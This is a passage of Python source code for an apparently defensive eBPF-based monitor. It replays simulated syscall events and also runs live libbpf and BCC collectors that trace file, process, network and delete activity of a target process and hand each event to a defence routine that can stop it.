                if not self.controller.wait_if_paused(pid):
                    final_status = "killed"
                    break

                event = dict(template)
                event["timestamp"] = _utc_now_iso()
                step_ms = 120 if (fast_burst and event.get("category") == "delete") else 350
                event["timestamp_ms"] = base_ms + (idx * step_ms)

                with self._lock:
                    flt_on = self.filtering_enabled

                # Simulate in-kernel loader noise suppression without dropping deterministic events
                if flt_on and self.on_kernel_stats:
                    self.on_kernel_stats({"delta_filtered": 3})

                keep_going = self._emit_and_defend(event)
                if not keep_going:
                    final_status = "killed"
                    break

                if self.step_delay > 0 and idx < len(sequence) - 1:
                    with self._lock:
                        cur_speed = self.speed
                    base_delay = self.step_delay * 0.35 if (fast_burst and event.get("category") == "delete") else self.step_delay
                    self._stop_event.wait(base_delay / cur_speed)
        finally:
            if self.on_complete:
                self.on_complete(self.session_id, final_status)

    def _run_core_agent_loop(self) -> None:
        """Live Linux libbpf CO-RE ring-buffer collector via src/kernel/core/aegis-agent."""
        final_status = "completed"
        try:
            if self.command and not self.target_pid:
                argv = shlex.split(self.command)
                self._proc = subprocess.Popen(argv)
                self.target_pid = self._proc.pid
                self.controller.register(self.target_pid, proc=self._proc, mock=False)
            elif self.target_pid:
                self.controller.register(self.target_pid, mock=False)
            else:
                raise ValueError("Either command or target_pid is required in libbpf-core mode")

            cmd = [str(CORE_AGENT_PATH), "--pid", str(self.target_pid)]
            if not self.filtering_enabled:
                cmd.append("--no-filter")
            if self.in_kernel_blocking:
                cmd.append("--in-kernel-block")
            if self.in_kernel_kill:
                cmd.append("--in-kernel-kill")

            self._agent_proc = subprocess.Popen(
                cmd,
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                text=True,
                bufsize=1,
            )
            self._send_agent_cmd({"cmd": "ignore_pid", "pid": os.getpid()})
            self.push_block_target(str(self.rule_engine.rules_path))
            cm = self.rule_engine.store._canary_manager
            if cm is not None and cm.armed:
                for p in cm.get_watched_paths():
                    self.push_block_target(p)
            with self._lock:
                self._active_pids.add(self.target_pid)

            stdout = self._agent_proc.stdout
            if stdout:
                for line in stdout:
                    if self._stop_event.is_set():
                        break
                    parsed = parse_core_agent_line(line)
                    if not parsed:
                        continue
                    if parsed["type"] == "kernel_stats":
                        if self.on_kernel_stats:
                            self.on_kernel_stats(parsed)
                        continue
                    evt = parsed["event"]
                    pid = int(evt.get("pid", 0))
                    if pid > 0:
                        self.controller.register(pid, mock=False)
                    if not self._emit_and_defend(evt):
                        self._stop_event.set()
                        break

            if self._stop_event.is_set():
                final_status = "stopped"
        except Exception:
            final_status = "error"
            raise
        finally:
            self._send_agent_cmd({"cmd": "shutdown"})
            if self._agent_proc and self._agent_proc.poll() is None:
                try:
                    self._agent_proc.terminate()
                except OSError:
                    pass
            if self.on_complete:
                self.on_complete(self.session_id, final_status)

    def _run_ebpf_loop(self) -> None:
        """Live Linux BCC eBPF loader and perf ring buffer reader."""
        final_status = "completed"
        try:
            from bcc import BPF  # type: ignore

            bpf_source = PROBES_PATH.read_text(encoding="utf-8")
            b = BPF(text=bpf_source)

            if self.command and not self.target_pid:
                argv = shlex.split(self.command)
                self._proc = subprocess.Popen(argv)
                self.target_pid = self._proc.pid
                self.controller.register(self.target_pid, proc=self._proc, mock=False)
            elif self.target_pid:
                self.controller.register(self.target_pid, mock=False)
            else:
                raise ValueError("Either command or target_pid is required in live eBPF mode")

            tracked = b.get_table("tracked_pids")
            tracked[ct.c_uint32(self.target_pid)] = ct.c_uint8(1)
            with self._lock:
                self._active_pids.add(self.target_pid)

            def _handle_perf(cpu: int, data: Any, size: int) -> None:
                if self._stop_event.is_set():
                    return
                raw = b["events"].event(data)
                evt_type = int(raw.event_type)
                pid = int(raw.pid)
                ppid = int(raw.ppid)
                comm = raw.comm.decode("utf-8", errors="replace").strip("\x00")
                filename = raw.filename.decode("utf-8", errors="replace").strip("\x00")
                args_str = raw.args.decode("utf-8", errors="replace").strip("\x00")

                if evt_type == EVENT_OPENAT:
                    category, syscall, target, details = "file", "openat", filename, {"flags": int(raw.flags)}
                elif evt_type == EVENT_EXECVE:
                    category, syscall, target, details = "process", "execve", filename, {"args": args_str}
                elif evt_type == EVENT_TCP_CONNECT:
                    ip_str = socket.inet_ntoa(struct.pack("I", raw.daddr))
                    port = int(raw.dport)
                    category, syscall, target, details = (
                        "network",
                        "tcp_v4_connect",
                        f"{ip_str}:{port}",
                        {"ip": ip_str, "port": port},
                    )
                elif evt_type == EVENT_UNLINKAT:
                    category, syscall, target, details = "delete", "unlinkat", filename, {"flags": int(raw.flags)}
                elif evt_type == EVENT_EXIT:
                    category, syscall, target, details = "process", "exit", comm, {}
                else:
                    return

                event = {
                    "timestamp": _utc_now_iso(),
                    "timestamp_ms": int(time.time() * 1000),
                    "pid": pid,
                    "ppid": ppid,
                    "comm": comm,
                    "category": category,
                    "syscall": syscall,
                    "target": target,
                    "details": details,
                }
                self.controller.register(pid, mock=False)
                if not self._emit_and_defend(event):
                    self._stop_event.set()

            b["events"].open_perf_buffer(_handle_perf)

            while not self._stop_event.is_set():
                b.perf_buffer_poll(timeout=150)
                if self._proc and self._proc.poll() is not None:
                    # Drain any remaining buffered events before exiting.
                    b.perf_buffer_poll(timeout=100)
                    break

            if self._stop_event.is_set():
                final_status = "stopped"
        except Exception:
            final_status = "error"
            raise
        finally:
            if self.on_complete:
                self.on_complete(self.session_id, final_status)
